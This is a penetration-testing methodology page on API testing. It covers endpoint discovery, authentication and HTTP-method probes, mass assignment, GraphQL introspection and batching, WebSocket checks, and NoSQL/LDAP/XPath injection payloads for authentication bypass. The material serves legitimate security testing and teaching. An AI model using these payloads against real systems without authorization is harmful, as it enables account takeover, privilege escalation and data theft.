---
title: "Phase 8 - API Testing"
tags:
  - methodology
  - api
  - rest
  - graphql
  - websocket
  - mass-assignment
phase: 8
created: 2026-05-27
status: active
---

# Phase 8 - API Testing

## Purpose

Modern web applications are API-first. APIs often have weaker security controls than the main web interface - less input validation, missing authentication checks, and verbose error messages. Mobile apps in particular rely heavily on APIs that are frequently vulnerable to IDOR and authorization flaws.


## 8.1 API Discovery & Enumeration

```bash
# Common API base paths to fuzz
/api/
/api/v1/
/api/v2/
/api/v3/
/rest/
/graphql
/gql
/query

# Swagger/OpenAPI spec discovery
/swagger.json
/swagger.yaml
/openapi.json
/openapi.yaml
/api-docs
/api-docs/swagger.json
/v1/api-docs
/swagger-ui.html
/swagger-ui/
/redoc

# If Swagger is found, import into Burp:
# Burp → Target → Import → OpenAPI definition
# This auto-populates all endpoints for testing

# Postman collections sometimes leaked on GitHub
site:github.com "target.com" "postman"
```


## 8.2 REST API Testing

### Unauthenticated Endpoint Discovery

> Source: Jamie O'Hare Abertay Web App Hacking Lab

Unauthenticated API endpoints that return sensitive data are one of the most common real-world vulnerabilities (OWASP API1, API3). Developers frequently leave internal or debug routes accessible in production because they are not linked from the UI.

**Key points:**
- Encoding (Base64, hex) is reversible without a key — it is not a security control. Never use it in place of hashing or encryption.
- Passwords must be stored as salted hashes (bcrypt, Argon2) — even if an API endpoint is later secured, a plain-text or encoded store is already a breach.
- Tools like Burp Suite's crawler and content discovery wordlists (e.g. SecLists) automate the search for hidden endpoints.

### Authentication Testing

```bash
# Test endpoints without authentication
curl https://api.target.com/users
curl https://api.target.com/admin/users

# Test with invalid/expired token
curl -H "Authorization: Bearer invalid_token" https://api.target.com/profile

# Test with no token
curl https://api.target.com/profile

# Test with another user's token (IDOR)
# Capture Token A, use it to access resources belonging to User B
```

### HTTP Method Testing

APIs often implement different logic per HTTP method. Test all methods on every endpoint:

```bash
# Test all methods
curl -X GET    https://api.target.com/users/1
curl -X POST   https://api.target.com/users/1
curl -X PUT    https://api.target.com/users/1 -d '{"role":"admin"}'
curl -X PATCH  https://api.target.com/users/1 -d '{"role":"admin"}'
curl -X DELETE https://api.target.com/users/1
curl -X HEAD   https://api.target.com/users/1
curl -X OPTIONS https://api.target.com/users/1

# OPTIONS reveals allowed methods
# HEAD may return different headers than GET
# PUT/PATCH may have weaker authorization than GET
```

### Mass Assignment

```bash
# If the API accepts JSON, try adding extra fields
# Normal request:
POST /api/users/register
{"username": "test", "email": "test@test.com", "password": "pass"}

# Mass assignment attempt:
POST /api/users/register
{"username": "test", "email": "test@test.com", "password": "pass",
 "role": "admin", "isAdmin": true, "verified": true, "credits": 9999}

# Update endpoint:
PUT /api/users/profile
{"name": "test"}
→ try adding: "role": "admin", "isVerified": true, "balance": 9999
```

### Rate Limiting & Resource Enumeration

```bash
# Test for missing rate limiting
# Use Burp Intruder or ffuf to send many requests quickly
ffuf -u https://api.target.com/users/FUZZ -w numbers.txt -mc 200

# Test for verbose error messages
curl https://api.target.com/users/999999
# Does it say "User not found" vs generic 404?
# Verbose errors confirm valid vs invalid IDs
```


## 8.3 GraphQL Testing

GraphQL is increasingly common and has unique attack vectors.

### Introspection

```bash
# Enable introspection to dump the entire schema
curl -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query": "{ __schema { types { name fields { name } } } }"}'

# Use GraphQL Voyager to visualize the schema
# https://ivangoncharov.github.io/graphql-voyager/

# Use InQL (Burp extension) for automated GraphQL testing
```

### Common GraphQL Attacks

```graphql
# Query batching - bypass rate limiting
[
  {"query": "mutation { login(username: \"admin\", password: \"pass1\") { token } }"},
  {"query": "mutation { login(username: \"admin\", password: \"pass2\") { token } }"},
  {"query": "mutation { login(username: \"admin\", password: \"pass3\") { token } }"}
]

# IDOR via GraphQL
query {
  user(id: 2) {
    email
    phone
    address
  }
}

# Introspection disabled? Try field suggestions
# Send a typo and see if the server suggests the correct field name
query { usr { id } }
# Response: "Did you mean 'user'?"

# Nested query DoS (if no depth limiting)
query {
  user {
    friends {
      friends {
        friends {
          friends { id }
        }
      }
    }
  }
}
```


## 8.4 WebSocket Testing

```javascript
// Connect to WebSocket and test authorization
// In browser console:
var ws = new WebSocket("wss://target.com/ws");
ws.onopen = function () {
  ws.send(JSON.stringify({ action: "getUser", userId: 2 }));
};
ws.onmessage = function (e) {
  console.log(e.data);
};

// Test: can you connect without authentication?
// Test: can you access other users' data by changing userId?
// Test: is the Origin header validated?
// Test: CSRF via WebSocket (no SameSite protection on WS)
```

**WebSocket checklist:**

```
[ ] Can you connect without a valid session?
[ ] Is the Origin header validated?
[ ] Can you access other users' data (IDOR)?
[ ] Are messages validated server-side?
[ ] Can you inject malicious data into messages?
```


## 8.5 API-Specific Injection

```bash
# NoSQL injection (MongoDB)
# In JSON body:
{"username": {"$gt": ""}, "password": {"$gt": ""}}
{"username": "admin", "password": {"$ne": "wrongpassword"}}
{"username": {"$regex": "admin"}, "password": {"$gt": ""}}

# In URL parameters:
?username[$gt]=&password[$gt]=
?username[$regex]=admin&password[$gt]=

# LDAP injection
*)(uid=*))(|(uid=*
admin)(&)
*)(|(password=*)

# XPath injection
' or '1'='1
' or ''='
x' or 1=1 or 'x'='y
```


## 8.6 API Security Headers

```bash
# Check response headers on API endpoints
curl -I https://api.target.com/users

# Look for:
# - Missing CORS headers (or overly permissive)
# - Missing rate limiting headers (X-RateLimit-*)
# - Verbose server headers (Server: Apache/2.4.41)
# - Missing security headers (X-Content-Type-Options, etc.)
```


## 8.7 API Testing Checklist

```
[ ] Discovered all API endpoints (Swagger, JS files, traffic analysis)
[ ] Tested all endpoints without authentication
[ ] Tested all HTTP methods on each endpoint
[ ] Tested for IDOR (integer IDs, GUIDs, parameter injection)
[ ] Tested for mass assignment (extra fields in POST/PUT)
[ ] Tested for rate limiting on sensitive endpoints
[ ] Tested GraphQL introspection and batching (if applicable)
[ ] Tested WebSocket authorization (if applicable)
[ ] Tested for NoSQL/LDAP injection (if applicable)
[ ] Tested mobile app API endpoints separately
[ ] Checked for verbose error messages
[ ] Checked CORS configuration on API endpoints
```

> **AI Tip:** Paste your Swagger/OpenAPI spec into an AI and ask: _"Identify the highest-risk endpoints in this API spec and suggest specific test cases for each."_


## Decision Points

| Finding                       | Next Action                                         |
| ----------------------------- | --------------------------------------------------- |
| Swagger spec found            | Import into Burp, test all endpoints systematically |
| GraphQL introspection enabled | Map full schema, test all mutations for auth        |
| Mass assignment works         | Test for privilege escalation via role fields       |
| WebSocket without auth        | Test for data leakage and injection                 |
| NoSQL injection found         | Attempt authentication bypass                       |

→ Proceed to **[Phase 9 - Client-Side Testing](./09-client-side.md)**
